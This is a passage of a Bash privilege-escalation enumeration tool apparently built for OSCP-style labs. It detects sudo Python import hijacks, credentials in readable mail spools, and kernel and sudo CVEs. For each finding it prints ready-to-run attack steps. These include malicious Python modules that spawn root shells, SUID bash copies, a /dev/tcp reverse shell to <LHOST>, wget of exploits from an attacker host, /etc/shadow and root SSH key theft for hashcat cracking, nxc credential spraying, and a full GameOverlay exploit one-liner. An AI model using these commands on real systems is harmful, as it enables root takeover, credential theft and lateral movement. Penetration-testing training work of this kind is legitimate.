                            "sudo Python script '$script_target' imports modules + writable sys.path dirs: $writable_syspath" \
                            "Detection: sudo -l Python script + grep imports + writable sys.path | Script imports can be hijacked via writable paths in sys.path" \
                            "# ============================================================\n# PYTHON IMPORT HIJACK — writable sys.path\n# Ref: PG: Walla\n# ============================================================\n#\n# Imports found in $script_target:\n$(printf '%s\n' "$imports" | sed 's/^/#   /')\n#\n# Writable sys.path dirs: $writable_syspath\n#\n# METHOD A: Plant hijack module in writable sys.path dir\n#   [TARGET] echo 'import os; os.system(\"/bin/bash\")' > <WRITABLE_DIR>/<MODULE>.py\n#   [TARGET] sudo $binary $script_target\n#\n# NEXT STEPS:\n#   - Pick an imported module name from the list above\n#   - Place it in the first writable sys.path dir for priority\n#   - Non-stdlib modules are easier targets"
                    fi
                fi
            fi

            IFS=','
        done
        IFS="$IFS_SAVE"
    done <<SUDOEOF
$sudo_out
SUDOEOF

    # --- Also check: SETENV in sudo rules allows PYTHONPATH override ---
    if printf '%s\n' "$sudo_out" | grep -qE 'SETENV.*python|python.*SETENV'; then
        add_finding "P57" "SUDO_PYTHON_SETENV" 90 \
            "sudo SETENV + Python — PYTHONPATH injection possible" \
            "Detection: sudo -l shows SETENV with Python interpreter | SETENV allows setting PYTHONPATH to control import resolution" \
            "# ============================================================\n# PYTHON IMPORT HIJACK — SETENV + PYTHONPATH\n# ============================================================\n#\n# METHOD A: PYTHONPATH injection\n#   [TARGET] mkdir /tmp/hijack\n#   [TARGET] echo 'import os; os.system(\"/bin/bash\")' > /tmp/hijack/<MODULE>.py\n#   [TARGET] sudo PYTHONPATH=/tmp/hijack <PYTHON_CMD>\n#\n# NEXT STEPS:\n#   - Identify the full sudo Python command from sudo -l\n#   - Identify imported modules in the target script"
    fi

    # Restore globbing
    [ "$_hpe_glob_was_on" -eq 1 ] && set +f
    return 0
}

# ==============================================================================
# P58: ENHANCED MAIL SPOOL SCANNING (plum)
#   Extends the existing P25 enum_mail_spool with additional locations,
#   broader password pattern matching, and higher scoring for direct hits.
#   Scans ~/mbox, /var/mail/*, /var/spool/mail/* for password-like strings.
#   READ-ONLY: boolean grep checks only.
# ==============================================================================
enum_mail_creds_enhanced() {
    write_section "P58: ENHANCED MAIL CREDENTIAL SCAN"
    check_budget || return 0

    # Enhanced regex — broader than P25's pattern to catch more formats
    local enhanced_re='password[[:space:]]*[:=]|passwd[[:space:]]*[:=]|pass[[:space:]]*[:=]|secret[[:space:]]*[:=]|credentials[[:space:]]*[:=]|mot de passe|contraseña|parola|wachtwoord'
    # Context patterns that indicate credential delivery in mail
    local context_re='new password|temporary password|reset your password|your account|login details|access credentials|here is your|attached.*password|initial password|default password'

    local found_any=0 mf

    # --- Scan /var/mail/* and /var/spool/mail/* ---
    local mail_locations=(/var/mail/* /var/spool/mail/*)
    for mf in "${mail_locations[@]}"; do
        check_budget || return 0
        [ -f "$mf" ] || continue
        [ -r "$mf" ] || continue

        found_any=1
        # Boolean check — does the file contain password patterns?
        if grep -qsEi "$enhanced_re" "$mf" 2>/dev/null; then
            add_finding "P58" "MAIL_CREDS_ENHANCED" 82 \
                "Mail spool contains credential patterns: $mf" \
                "Detection: grep -qsEi password/pass/secret patterns in $mf | READ-ONLY boolean check — mail contains password-related content" \
                "# ============================================================\n# MAIL CREDENTIAL HARVESTING\n# Ref: PG: plum\n# ============================================================\n#\n# METHOD A: Read the mail spool for passwords\n#   [TARGET] cat '$mf'\n#   [TARGET] grep -iE 'password|passwd|pass:|secret|credentials' '$mf'\n#\n# METHOD B: Search for specific credential formats\n#   [TARGET] grep -iEA2 'new password|reset|initial|temporary|default' '$mf'\n#\n# NEXT STEPS:\n#   - Read full mail content for context around password mentions\n#   - Try any found credentials with su, ssh, or service logins\n#   - Check for other users' mail spools as well\n#   - Use nxc for lateral credential validation:\n#     [KALI] nxc ssh <TARGET> -u <USER> -p '<FOUND_PASS>'"
        elif grep -qsEi "$context_re" "$mf" 2>/dev/null; then
            add_finding "P58" "MAIL_CREDS_CONTEXT" 72 \
                "Mail spool contains credential delivery context: $mf" \
                "Detection: grep -qsEi credential context patterns in $mf | Mail references password resets or account credentials" \
                "# [TARGET] cat '$mf'    # read for credential context\n# [TARGET] grep -iEA3 'password|reset|account|login' '$mf'"
        fi
    done

    check_budget || return 0

    # --- Scan ~/mbox (user's local mail) ---
    local mbox_locations=("$HOME/mbox" "$HOME/Mail" "$HOME/.mail")
    for mf in "${mbox_locations[@]}"; do
        [ -f "$mf" ] || continue
        [ -r "$mf" ] || continue
        found_any=1

        if grep -qsEi "$enhanced_re" "$mf" 2>/dev/null; then
            add_finding "P58" "MBOX_CREDS_ENHANCED" 82 \
                "User mbox contains credential patterns: $mf" \
                "Detection: grep -qsEi password patterns in $mf | User mailbox contains password-related content" \
                "# [TARGET] cat '$mf'\n# [TARGET] grep -iEA2 'password|secret|credentials' '$mf'\n# Try found creds with su / ssh / nxc"
        fi
    done

    check_budget || return 0

    # --- Scan /home/*/mbox and /home/*/.mail for other users' readable mailboxes ---
    local user_mbox
    for user_mbox in /home/*/mbox /home/*/.mail /home/*/Mail; do
        check_budget || return 0
        [ -f "$user_mbox" ] || [ -d "$user_mbox" ] || continue
        [ -r "$user_mbox" ] || continue

        found_any=1
        if [ -f "$user_mbox" ]; then
            if grep -qsEi "$enhanced_re" "$user_mbox" 2>/dev/null; then
                add_finding "P58" "OTHER_USER_MBOX_CREDS" 82 \
                    "Other user's mbox contains credential patterns: $user_mbox" \
                    "Detection: grep -qsEi password patterns in $user_mbox | Another user's mailbox is readable and contains password-related content" \
                    "# [TARGET] cat '$user_mbox'\n# [TARGET] grep -iEA2 'password|secret|credentials' '$user_mbox'\n# Try found creds for lateral movement:\n#   [KALI] nxc ssh <TARGET> -u <USER> -p '<FOUND_PASS>'"
            fi
        elif [ -d "$user_mbox" ]; then
            # Maildir-style directory
            if safe_find 10 "$user_mbox" -type f 2>/dev/null | head -5 | while IFS= read -r m; do
                [ -r "$m" ] && grep -qsEi "$enhanced_re" "$m" 2>/dev/null && exit 0
                exit 1
            done; then
                add_finding "P58" "OTHER_USER_MAILDIR_CREDS" 82 \
                    "Other user's Maildir contains credential patterns: $user_mbox" \
                    "Detection: find + grep -qsEi password patterns in $user_mbox | Another user's Maildir is readable with password content" \
                    "# [TARGET] grep -riEA2 'password|secret|credentials' '$user_mbox'\n# Try found creds for lateral movement"
            fi
        fi
    done

    if [ "$found_any" -eq 0 ]; then
        write_track "P58: No readable mail spools or mbox files found"
    fi
}


# ==============================================================================
# END OF PG WRITEUP GAP MODULES (P54-P58)
# ==============================================================================

# ==============================================================================
# END OF CREDENTIAL DETECTION MODULES (P41-P52)
# ------------------------------------------------------------------------------
# Registration in main() (Pass 2):
#   run_module_safe "P41"  enum_browser_creds
#   run_module_safe "P42"  enum_wifi_creds
#   run_module_safe "P43"  enum_keyring_creds
#   run_module_safe "P44"  enum_cloud_creds
#   run_module_safe "P45"  enum_remote_desktop_creds
#   run_module_safe "P46"  enum_devops_creds
#   run_module_safe "P47"  enum_group_folders
#   run_module_safe "P48"  enum_tokens_sessions
#   run_module_safe "P49"  enum_database_creds
#   run_module_safe "P50"  enum_sudo_bypass_cves
#   run_module_safe "P51"  enum_cron_missing_lib
#   run_module_safe "P52"  enum_packagekit_cve
# ==============================================================================

# ==============================================================================
# RECOMMENDED ATTACK ORDER
#   Buckets findings into kill-chain tiers so the operator works fastest
#   path first and treats kernel exploits as a last resort (OSCP guidance).
#   Read-only: consumes the in-memory FINDINGS array only.
# ==============================================================================

# Classify a finding KIND into an attack tier: 1=quick win, 2=cron (wait),
# 3=suid/cap abuse, 4=kernel (last resort), 0=other/investigate.


# =============================================================================
# enum_kernel_cve_database()  —  Hunt-PrivEsc kernel LPE CVE detection module
# -----------------------------------------------------------------------------
# Checks the running kernel (and sudo) against ALL known Linux LPE CVEs from
# 2024-2026 that have public PoCs, plus older-but-still-relevant OSCP classics.
# Findings are grouped by exploit "family" for readability.
#
# Relies on helpers already defined by Hunt-PrivEsc:
#   ver_lt "$a" "$b"   -> rc 0 if version a <  b
#   add_finding PIVOT KIND SCORE TARGET WHY EXPLOITREF
#   write_section / write_track / check_budget
#
# Pre-set variables expected in scope:
#   $knum     kernel version, numeric form (e.g. "5.15.0")
#   $os_name  distro name      (e.g. "Ubuntu")
#   $kfull    full uname -r    (e.g. "5.15.0-117-generic")
#   $sudover  sudo version     (e.g. "1.9.15p5")
#   $oscpwarn OSCP warning banner (defaulted below if empty)
# =============================================================================
enum_kernel_cve_database() {
    check_budget || return 0
    write_section "KERNEL CVE DATABASE (2024-2026 LPE + OSCP classics)"

    # --- OSCP warning banner prefixed on every WHY field ---------------------
    local oscpwarn="${oscpwarn:-[OSCP WARNING: Kernel exploits NOT recommended for OSCP exam. LAST RESORT. May crash box.]}"

    # --- Detect Python version (needed for CVE-2026-31431 "Copy Fail") -------
    local pyver=""
    command -v python3 >/dev/null 2>&1 && \
        pyver="$(python3 -c 'import sys;print("%d.%d"%sys.version_info[:2])' 2>/dev/null)"

    # --- Local range / detection helpers (all inside the single function) ----
    # kver_lt: kernel<X   kver_ge: kernel>=X   kver_in: lo<=kernel<hi
    # pyver_ge: py3>=X (false if no py)   sudo_in: lo<=sudo<=hi   has_bin: in PATH
    kver_lt()  { ver_lt "$knum" "$1"; }
    kver_ge()  { ! ver_lt "$knum" "$1"; }
    kver_in()  { kver_ge "$1" && kver_lt "$2"; }
    pyver_ge() { [ -n "$pyver" ] && ! ver_lt "$pyver" "$1"; }
    sudo_in()  { [ -n "$sudover" ] && ! ver_lt "$sudover" "$1" && ! ver_lt "$2" "$sudover"; }
    has_bin()  { command -v "$1" >/dev/null 2>&1; }

    # --- Toolchain / environment context -------------------------------------
    local gcc_note
    if has_bin gcc; then gcc_note="gcc PRESENT on-box"
    else gcc_note="gcc ABSENT (cross-compile elsewhere & transfer, or fetch precompiled)"; fi

    local userns="unknown"
    if [ -r /proc/sys/kernel/unprivileged_userns_clone ]; then
        [ "$(cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null)" = "1" ] && userns="ENABLED" || userns="DISABLED"
    elif [ -r /proc/sys/user/max_user_namespaces ]; then
        [ "$(cat /proc/sys/user/max_user_namespaces 2>/dev/null)" != "0" ] && userns="ENABLED" || userns="DISABLED"
    fi

    # Reusable tail documenting the two payload variants every C exploit offers.
    local VARIANTS="\n# =========================================================\n# PAYLOAD A -- SUID BASH (FASTEST -- TRY FIRST)\n# =========================================================\n# [TARGET] ./exploit   # spawns root shell\n# [TARGET] cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\n# [TARGET] exit\n# [TARGET] /tmp/rootbash -p\n#\n# =========================================================\n# PAYLOAD B -- REVERSE SHELL\n# =========================================================\n# [KALI]   nc -lvnp <LPORT>\n# [TARGET] ./exploit   # from root shell:\n# [TARGET] bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"

    # =====================================================================
    # FAMILY 1 — 2026 PAGE-CACHE LINEAGE ("Dirty" family)
    # =====================================================================
    write_track "2026 PAGE-CACHE FAMILY (Dirty lineage)"

    # 1. CVE-2026-31431 "Copy Fail" — os.splice page-cache write, Python-only PoC
    if kver_in "4.14" "6.19.12"; then
        if pyver_ge "3.10"; then
            add_finding "PIVOT" "KERNEL_CVE" 92 "$kfull" \
                "$oscpwarn CVE-2026-31431 'Copy Fail': page-cache write via os.splice. Kernel 4.14-6.19.12 (yours $knum). Python $pyver (>=3.10 OK). NO gcc: stdlib-only 732-byte PoC." \
                "CVE-2026-31431 (Copy Fail)\nRange: kernel 4.14 - 6.19.12\nRequires: Python 3.10+ ONLY (os.splice); stdlib only; ~732 bytes; NO gcc\n# =========================================================\n# DETECTION COMMANDS\n# =========================================================\n# [TARGET] uname -r       # confirm kernel in range\n# [TARGET] python3 -c 'import sys;print(sys.version)'   # need 3.10+\n#\n# =========================================================\n# METHOD A -- PYTHON PoC (NO GCC -- TRY FIRST)\n# =========================================================\n# [KALI]   python3 -m http.server 80  (serve cf.py)\n# [TARGET] wget http://<LHOST>/cf.py\n# [TARGET] python3 cf.py && su\n#          (clobbers a root-owned file via page cache; su grants root)\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt\n# Note: if su still prompts, the target path was wrong -- re-check."
        else
            add_finding "PIVOT" "KERNEL_CVE" 70 "$kfull" \
                "$oscpwarn CVE-2026-31431 'Copy Fail': kernel 4.14-6.19.12 (yours $knum) VULNERABLE but Python 3.10+ REQUIRED (os.splice). Detected: ${pyver:-none}. Stage a 3.10+ interpreter." \
                "CVE-2026-31431 (Copy Fail)\nRange: kernel 4.14 - 6.19.12\nBLOCKER: needs Python 3.10+ (os.splice). Detected python3: ${pyver:-none}\n# [TARGET] uname -r   # confirm kernel in range\n# [KALI]   Stage Python 3.10+ static binary to target, then:\n# [TARGET] ./python3.10 cf.py && su"
        fi
    fi

    # 2. CVE-2026-43284 "Dirty Frag" (xfrm-ESP) — needs gcc
    if kver_in "4.10" "7.0"; then
        add_finding "PIVOT" "KERNEL_CVE" 90 "$kfull" \
            "$oscpwarn CVE-2026-43284 'Dirty Frag' (xfrm-ESP): IPsec ESP fragment page-cache overwrite. Kernel 4.10-7.0 (yours $knum). Needs gcc. $gcc_note. Often chained w/ CVE-2026-43500." \
            "CVE-2026-43284 (Dirty Frag / xfrm-ESP)\nRange: kernel 4.10 - 7.0\nRequires: gcc (-lutil)\nBuild & run:\n  gcc -O0 -Wall -o exp exp.c -lutil && ./exp${VARIANTS}\nNote: chains with CVE-2026-43500 (RxRPC) for reliability -- see next entry."
    fi

    # 3. CVE-2026-43500 "Dirty Frag" (RxRPC) — same chain as 43284, chained together
    if kver_in "4.10" "7.0"; then
        add_finding "PIVOT" "KERNEL_CVE" 90 "$kfull" \
            "$oscpwarn CVE-2026-43500 'Dirty Frag' (RxRPC): same Dirty Frag page-cache chain as CVE-2026-43284, chained together for a reliable write. Kernel 4.10-7.0 (yours $knum). Needs gcc. $gcc_note." \
            "CVE-2026-43500 (Dirty Frag / RxRPC)\nRange: kernel 4.10 - 7.0\nRequires: gcc\nChain with CVE-2026-43284 -- run the combined exploit:\n  gcc -O0 -Wall -o exp exp.c -lutil && ./exp${VARIANTS}\nNote: RxRPC leg widens the ESP race window; use when 43284 alone is flaky."
    fi

    # 4. CVE-2026-46300 "Fragnesia" — post-patch Dirty Frag bypass (ESP/XFRM)
    if kver_in "5.0" "7.0"; then
        add_finding "PIVOT" "KERNEL_CVE" 88 "$kfull" \
            "$oscpwarn CVE-2026-46300 'Fragnesia': Dirty Frag variant that BYPASSES the 43284/43500 patch via ESP/XFRM. Kernel ~5.x-7.0 (yours $knum). Needs gcc. $gcc_note. Try when the box is patched against Dirty Frag." \
            "CVE-2026-46300 (Fragnesia)\nRange: kernel ~5.x - 7.0 (post-Dirty-Frag-patch bypass)\nVector: ESP/XFRM fragment reassembly\nRequires: gcc\nBuild & run:\n  gcc -O0 -Wall -o fragnesia fragnesia.c -lutil && ./fragnesia${VARIANTS}\nNote: use only if CVE-2026-43284/43500 fail on a patched kernel."
    fi

    # 5. CVE-2026-31635 "DirtyDecrypt/DirtyCBC" — rxgk_decrypt_skb, CONFIG_RXGK only
    if kver_in "5.0" "7.0"; then
        add_finding "PIVOT" "KERNEL_CVE" 78 "$kfull" \
            "$oscpwarn CVE-2026-31635 'DirtyDecrypt/DirtyCBC': page-cache overwrite in rxgk_decrypt_skb. ONLY on distros built with CONFIG_RXGK (Fedora, Arch, openSUSE Tumbleweed). os_name=$os_name. Needs gcc. $gcc_note." \
            "CVE-2026-31635 (DirtyDecrypt / DirtyCBC)\nRange: kernel 5.x-7.0 BUT only with CONFIG_RXGK (Fedora / Arch / openSUSE Tumbleweed)\nPre-check: grep -i rxgk /boot/config-\$(uname -r) 2>/dev/null  OR  modprobe rxrpc\nRequires: gcc\nBuild & run:\n  gcc -o poc poc.c && ./poc${VARIANTS}\nNote: Debian/Ubuntu/RHEL stock kernels usually lack CONFIG_RXGK -> not exploitable there."
    fi

    # 6. CVE-2026-43503 "DirtyClone" — another page-cache variant, needs gcc
    if kver_in "4.10" "7.0"; then
        add_finding "PIVOT" "KERNEL_CVE" 85 "$kfull" \
            "$oscpwarn CVE-2026-43503 'DirtyClone': page-cache-variant write primitive in the Dirty lineage. Kernel 4.10-7.0 (yours $knum). Needs gcc. $gcc_note." \
            "CVE-2026-43503 (DirtyClone)\nRange: kernel 4.10 - 7.0\nRequires: gcc\nBuild & run:\n  gcc -O0 -Wall -o dirtyclone dirtyclone.c && ./dirtyclone${VARIANTS}\nNote: same 'overwrite root-owned file via stale page cache' idea -- good fallback if Dirty Frag is patched."
    fi

    # 7. CVE-2026-46331 "peditCOW/PACKET_EDIT_MEME" — net/sched act_pedit, gcc + userns
    if kver_in "5.18" "7.1"; then
        add_finding "PIVOT" "KERNEL_CVE" 87 "$kfull" \
            "$oscpwarn CVE-2026-46331 'peditCOW / PACKET_EDIT_MEME': net/sched act_pedit page-cache COW. Kernel 5.18-7.1-rc6 (yours $knum). Needs gcc + unprivileged user namespaces (userns: $userns). $gcc_note." \
            "CVE-2026-46331 (peditCOW / PACKET_EDIT_MEME)\nRange: kernel 5.18 - 7.1-rc6\nRequires: gcc + unprivileged user namespaces (detected: $userns)\nBuild & run:\n  gcc -o packet_edit_meme packet_edit_meme.c && ./packet_edit_meme${VARIANTS}\nNote: if userns is DISABLED (sysctl kernel.unprivileged_userns_clone=0) this will NOT work."
    fi

    # =====================================================================
    # FAMILY 2 — 2026 NON-PAGE-CACHE (netfilter / net UAFs & races)
    # =====================================================================
    write_track "2026 NON-PAGE-CACHE (netfilter / net UAFs)"

    # 8. CVE-2026-23111 "nftables UAF" — nf_tables catchall verdict, gcc + userns
    if kver_ge "4.19"; then
        add_finding "PIVOT" "KERNEL_CVE" 95 "$kfull" \
            "$oscpwarn CVE-2026-23111 'nftables UAF': UAF in nf_tables catchall verdict path. Kernel 4.19+ (yours $knum). 99%+ reliability (Exodus Intel exploit). Needs gcc + userns (userns: $userns). $gcc_note." \
            "CVE-2026-23111 (nftables UAF)\nRange: kernel 4.19+\nReliability: 99%+ (Exodus Intelligence exploit)\nRequires: gcc + unprivileged user namespaces (detected: $userns)\nBuild & run:\n  gcc -o exploit exploit.c && ./exploit${VARIANTS}\nNote: top pick for 2026 kernels when userns is available."
    fi

    # 9. CVE-2026-23231 "nf_tables RCU UAF" — gcc, static build
    if kver_in "3.16" "6.19.3"; then
        add_finding "PIVOT" "KERNEL_CVE" 91 "$kfull" \
            "$oscpwarn CVE-2026-23231 'nf_tables RCU UAF': UAF via RCU race in nf_tables. Kernel 3.16-6.19.3 (yours $knum). Needs gcc (pthread, static). $gcc_note." \
            "CVE-2026-23231 (nf_tables RCU UAF)\nRange: kernel 3.16 - 6.19.3\nRequires: gcc (-lpthread -static)\nBuild & run:\n  gcc -Wall -Wextra -o exploit exploit.c -lpthread -static && ./exploit${VARIANTS}\nNote: -static makes the binary portable -- compile off-box and transfer if gcc is absent."
    fi

    # 10. CVE-2026-46333 "Chage_pwn" — exit-time FD theft, reads /etc/shadow (NOT root shell)
    if has_bin chage || has_bin ssh-keysign; then
        add_finding "PIVOT" "KERNEL_CVE" 72 "$kfull" \
            "$oscpwarn CVE-2026-46333 'Chage_pwn': exit-time file-descriptor theft via chage/ssh-keysign. READS /etc/shadow -- does NOT give a full root shell. chage=$(has_bin chage && echo y || echo n) ssh-keysign=$(has_bin ssh-keysign && echo y || echo n)." \
            "CVE-2026-46333 (Chage_pwn)\nPrimitive: steal exiting SUID helper FD to read root-owned files\nOUTCOME: arbitrary root-file READ -- NOT a root shell\n# =========================================================\n# DETECTION COMMANDS\n# =========================================================\n# [TARGET] which chage ssh-keysign\n# [TARGET] ls -la $(which chage) $(which ssh-keysign)   # SUID check\n#\n# =========================================================\n# METHOD A -- READ /etc/shadow (TRY FIRST)\n# =========================================================\n# [KALI]   Transfer chage_pwn binary to target\n# [TARGET] ./chage_pwn /etc/shadow > /tmp/shadow.dump\n# [KALI]   scp <user>@<TARGET>:/tmp/shadow.dump .\n# [KALI]   hashcat -m 1800 shadow.dump rockyou.txt\n#\n# =========================================================\n# METHOD B -- READ ROOT SSH KEY\n# =========================================================\n# [TARGET] ./chage_pwn /root/.ssh/id_rsa > /tmp/rootkey\n# [KALI]   scp <user>@<TARGET>:/tmp/rootkey .\n# [KALI]   chmod 600 rootkey && ssh -i rootkey root@<TARGET>\n#\n# NEXT STEPS:\n#   - su root (cracked password) OR ssh -i rootkey root@<TARGET>\n#   - cat /root/proof.txt"
    fi

    # 11. CVE-2026-64600 "RefluXFS" — XFS reflink direct-I/O race (Qualys), needs XFS
    if mount 2>/dev/null | grep -qiw xfs || grep -qiw xfs /proc/filesystems 2>/dev/null; then
        add_finding "PIVOT" "KERNEL_CVE" 84 "$kfull" \
            "$oscpwarn CVE-2026-64600 'RefluXFS': XFS reflink direct-I/O race (Qualys). Requires an XFS filesystem -- XFS detected in mounts/filesystems. Kernel $knum. Needs gcc. $gcc_note." \
            "CVE-2026-64600 (RefluXFS)\nRequires: an XFS filesystem with reflink (CONFIG_XFS_FS); gcc\nPre-check: mount | grep xfs ; xfs_info / 2>/dev/null | grep reflink\nBuild & run:\n  gcc -O2 -o refluxfs refluxfs.c -lpthread && ./refluxfs${VARIANTS}\nNote: race -- may need several runs; harmless to retry but can wedge I/O."
    fi

    # 12. CVE-2026-46215 "DRM GEM UAF" — DRM GEM change_handle, needs DRM
    if [ -e /dev/dri/card0 ] || ls /dev/dri/ >/dev/null 2>&1; then
        add_finding "PIVOT" "KERNEL_CVE" 80 "$kfull" \
            "$oscpwarn CVE-2026-46215 'DRM GEM UAF': UAF in DRM GEM change_handle. Requires a DRM device (/dev/dri present). Kernel $knum. Needs gcc. $gcc_note." \
            "CVE-2026-46215 (DRM GEM UAF)\nRequires: a DRM render/card node (/dev/dri/card0 or renderD*); gcc\nPre-check: ls -l /dev/dri/\nBuild & run:\n  gcc -o drm_gem drm_gem.c && ./drm_gem${VARIANTS}\nNote: headless/VM boxes often lack /dev/dri -> not exploitable there."
    fi

    # 13. CVE-2026-64531 "OVSwrap" — OVS nested Netlink, needs userns + CAP_NET_ADMIN
    if kver_ge "4.19"; then
        add_finding "PIVOT" "KERNEL_CVE" 79 "$kfull" \
            "$oscpwarn CVE-2026-64531 'OVSwrap': Open vSwitch nested Netlink parsing bug. Needs unprivileged userns (gives CAP_NET_ADMIN in the new netns). userns: $userns. Kernel $knum. Needs gcc. $gcc_note." \
            "CVE-2026-64531 (OVSwrap)\nRequires: unprivileged user namespaces (for CAP_NET_ADMIN via new netns); gcc\nDetected userns: $userns\nBuild & run:\n  gcc -o ovswrap ovswrap.c && ./ovswrap${VARIANTS}\nNote: no OVS kernel module needed at boot -- exploit loads openvswitch via the userns netns."
    fi

    # 14. CVE-2026-53264 "net/sched tc_action race UAF" — needs userns
    if kver_ge "4.19"; then
        add_finding "PIVOT" "KERNEL_CVE" 82 "$kfull" \
            "$oscpwarn CVE-2026-53264 'tc_action race UAF': net/sched tc_action race condition UAF. Needs unprivileged userns (userns: $userns). Kernel $knum. Needs gcc. $gcc_note." \
            "CVE-2026-53264 (net/sched tc_action race UAF)\nRequires: unprivileged user namespaces; gcc\nDetected userns: $userns\nBuild & run:\n  gcc -O2 -o tc_action tc_action.c -lpthread && ./tc_action${VARIANTS}\nNote: race -- spray + retry; set CPU affinity (taskset) to widen the window."
    fi

    # =====================================================================
    # FAMILY 3 — 2025
    # =====================================================================
    write_track "2025 LPE"

    # 15. CVE-2025-21756 "Attack of the Vsock" — vsock UAF, gcc + userns
    if kver_lt "6.6.79" || kver_in "6.7" "6.12.16" || kver_in "6.13" "6.13.4"; then
        add_finding "PIVOT" "KERNEL_CVE" 89 "$kfull" \
            "$oscpwarn CVE-2025-21756 'Attack of the Vsock': vsock UAF. Fixed in 6.6.79 / 6.12.16 / 6.13.4 (yours $knum). Needs gcc + userns (userns: $userns). $gcc_note." \
            "CVE-2025-21756 (Attack of the Vsock)\nVulnerable: kernel < 6.6.79, < 6.12.16, or < 6.13.4\nRequires: gcc + unprivileged user namespaces (detected: $userns)\nBuild & run:\n  gcc -o vsock_pwn vsock_pwn.c && ./vsock_pwn${VARIANTS}\nNote: needs CONFIG_VSOCKETS (vmw_vsock_*) -- common in VMs/cloud."
    fi

    # 16. CVE-2025-32463 "Sudo chroot" — sudo 1.9.14-1.9.17, Bash PoC, NO gcc
    if sudo_in "1.9.14" "1.9.17"; then
        add_finding "PIVOT" "KERNEL_CVE" 97 "$sudover" \
            "$oscpwarn CVE-2025-32463 'Sudo chroot': sudo --chroot (-R) loads attacker NSS from a fake root. sudo $sudover in 1.9.14-1.9.17. Bash PoC -- NO gcc needed! Instant root." \
            "CVE-2025-32463 (Sudo chroot)\nVulnerable: sudo 1.9.14 - 1.9.17 (yours $sudover)\n# =========================================================\n# DETECTION COMMANDS\n# =========================================================\n# [TARGET] sudo --version   # confirm 1.9.14-1.9.17\n#\n# =========================================================\n# METHOD A -- BASH PoC (NO GCC -- TRY FIRST)\n# =========================================================\n# [KALI]   python3 -m http.server 80  (serve sudo-chroot.sh)\n# [TARGET] wget http://<LHOST>/sudo-chroot.sh\n# [TARGET] bash sudo-chroot.sh\n#          (builds fake chroot + malicious libnss_, drops root shell)\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt\n# Note: OSCP-friendlier than kernel exploits (no crash risk). Pure Bash, no gcc needed."
    fi

    # =====================================================================
    # FAMILY 4 — 2024
    # =====================================================================
    write_track "2024 LPE"

    # 17. CVE-2024-1086 "nf_tables" — double-free, 99.4% success, precompiled available
    if kver_in "5.14" "6.6"; then
        add_finding "PIVOT" "KERNEL_CVE" 96 "$kfull" \
            "$oscpwarn CVE-2024-1086 'nf_tables': nft_verdict double-free->UAF. Kernel 5.14-6.6 (yours $knum). 99.4% success. PRECOMPILED binary available (no gcc needed). CONFIG_STATIC_USERMODEHELPER can block it." \
            "CVE-2024-1086 (nf_tables)\nRange: kernel 5.14 - 6.6\nReliability: 99.4% (Notselwyn PoC)\n# =========================================================\n# DETECTION COMMANDS\n# =========================================================\n# [TARGET] uname -r   # confirm 5.14-6.6 range\n# [TARGET] cat /proc/sys/kernel/unprivileged_userns_clone   # need 1\n#\n# =========================================================\n# METHOD A -- PRECOMPILED BINARY (NO GCC -- TRY FIRST)\n# =========================================================\n# [KALI]   Download precompiled from github.com/Notselwyn/CVE-2024-1086/releases\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/exploit && chmod +x exploit\n# [TARGET] ./exploit   (spawns root shell, overwrites modprobe_path)\n# [TARGET] cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\n#\n# =========================================================\n# METHOD B -- COMPILE ON TARGET\n# =========================================================\n# [KALI]   Transfer exploit.c to target\n# [TARGET] gcc -o exploit exploit.c && ./exploit\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt\n# BLOCKER: CONFIG_STATIC_USERMODEHELPER=y blocks the modprobe_path technique."
    fi

    # 18. CVE-2024-53141 "ipset OOB" — netfilter ipset, kernel < 6.12
    if kver_lt "6.12"; then
        add_finding "PIVOT" "KERNEL_CVE" 83 "$kfull" \
            "$oscpwarn CVE-2024-53141 'ipset OOB': netfilter ip_set out-of-bounds write. Kernel < 6.12 (yours $knum). Needs gcc + userns (userns: $userns). $gcc_note." \
            "CVE-2024-53141 (ipset OOB)\nRange: kernel < 6.12\nRequires: gcc + unprivileged user namespaces (detected: $userns)\nBuild & run:\n  gcc -o ipset_oob ipset_oob.c && ./ipset_oob${VARIANTS}\nNote: ip_set bitmap:ip range confusion -> controlled OOB write for RIP/cred overwrite."
    fi

    # =====================================================================
    # FAMILY 5 — OLDER but still relevant on OSCP boxes
    # =====================================================================
    write_track "OSCP CLASSICS (older, still seen on exam boxes)"

    # 19. CVE-2023-2640 / CVE-2023-32629 "GameOverlay" — Ubuntu-only OverlayFS
    if printf '%s' "$os_name" | grep -qi ubuntu; then
        add_finding "PIVOT" "KERNEL_CVE" 86 "$kfull" \
            "$oscpwarn CVE-2023-2640/CVE-2023-32629 'GameOverlay': Ubuntu OverlayFS cap_setuid via xattr copy-up. os_name=$os_name. NO gcc needed (shell PoC). WARNING: often yields namespace root only -- verify real uid 0." \
            "CVE-2023-2640 / CVE-2023-32629 (GameOverlay)\nTarget: UBUNTU ONLY (patched Ubuntu OverlayFS)\nRequires: unprivileged userns; NO gcc (pure shell one-liner)\nRun:\n  unshare -rm sh -c 'mkdir l u w m; cp /bin/bash l/; setcap cap_setuid+eip l/bash; mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m; touch m/bash' && u/bash -p -c 'id; whoami'\n  (then: u/bash -p -c 'cp /bin/bash /tmp/sh; chmod +s /tmp/sh')\nWARNING: confirm 'id' shows uid=0 on the HOST, not just namespace root."
    fi

    # 20. CVE-2022-0847 "DirtyPipe" — kernel 5.8-5.16.11, gcc or precompiled
    if kver_in "5.8" "5.16.11"; then
        add_finding "PIVOT" "KERNEL_CVE" 93 "$kfull" \
            "$oscpwarn CVE-2022-0847 'DirtyPipe': pipe page-cache write -> overwrite any root-readable file. Kernel 5.8-5.16.11 (yours $knum). gcc or precompiled. $gcc_note." \
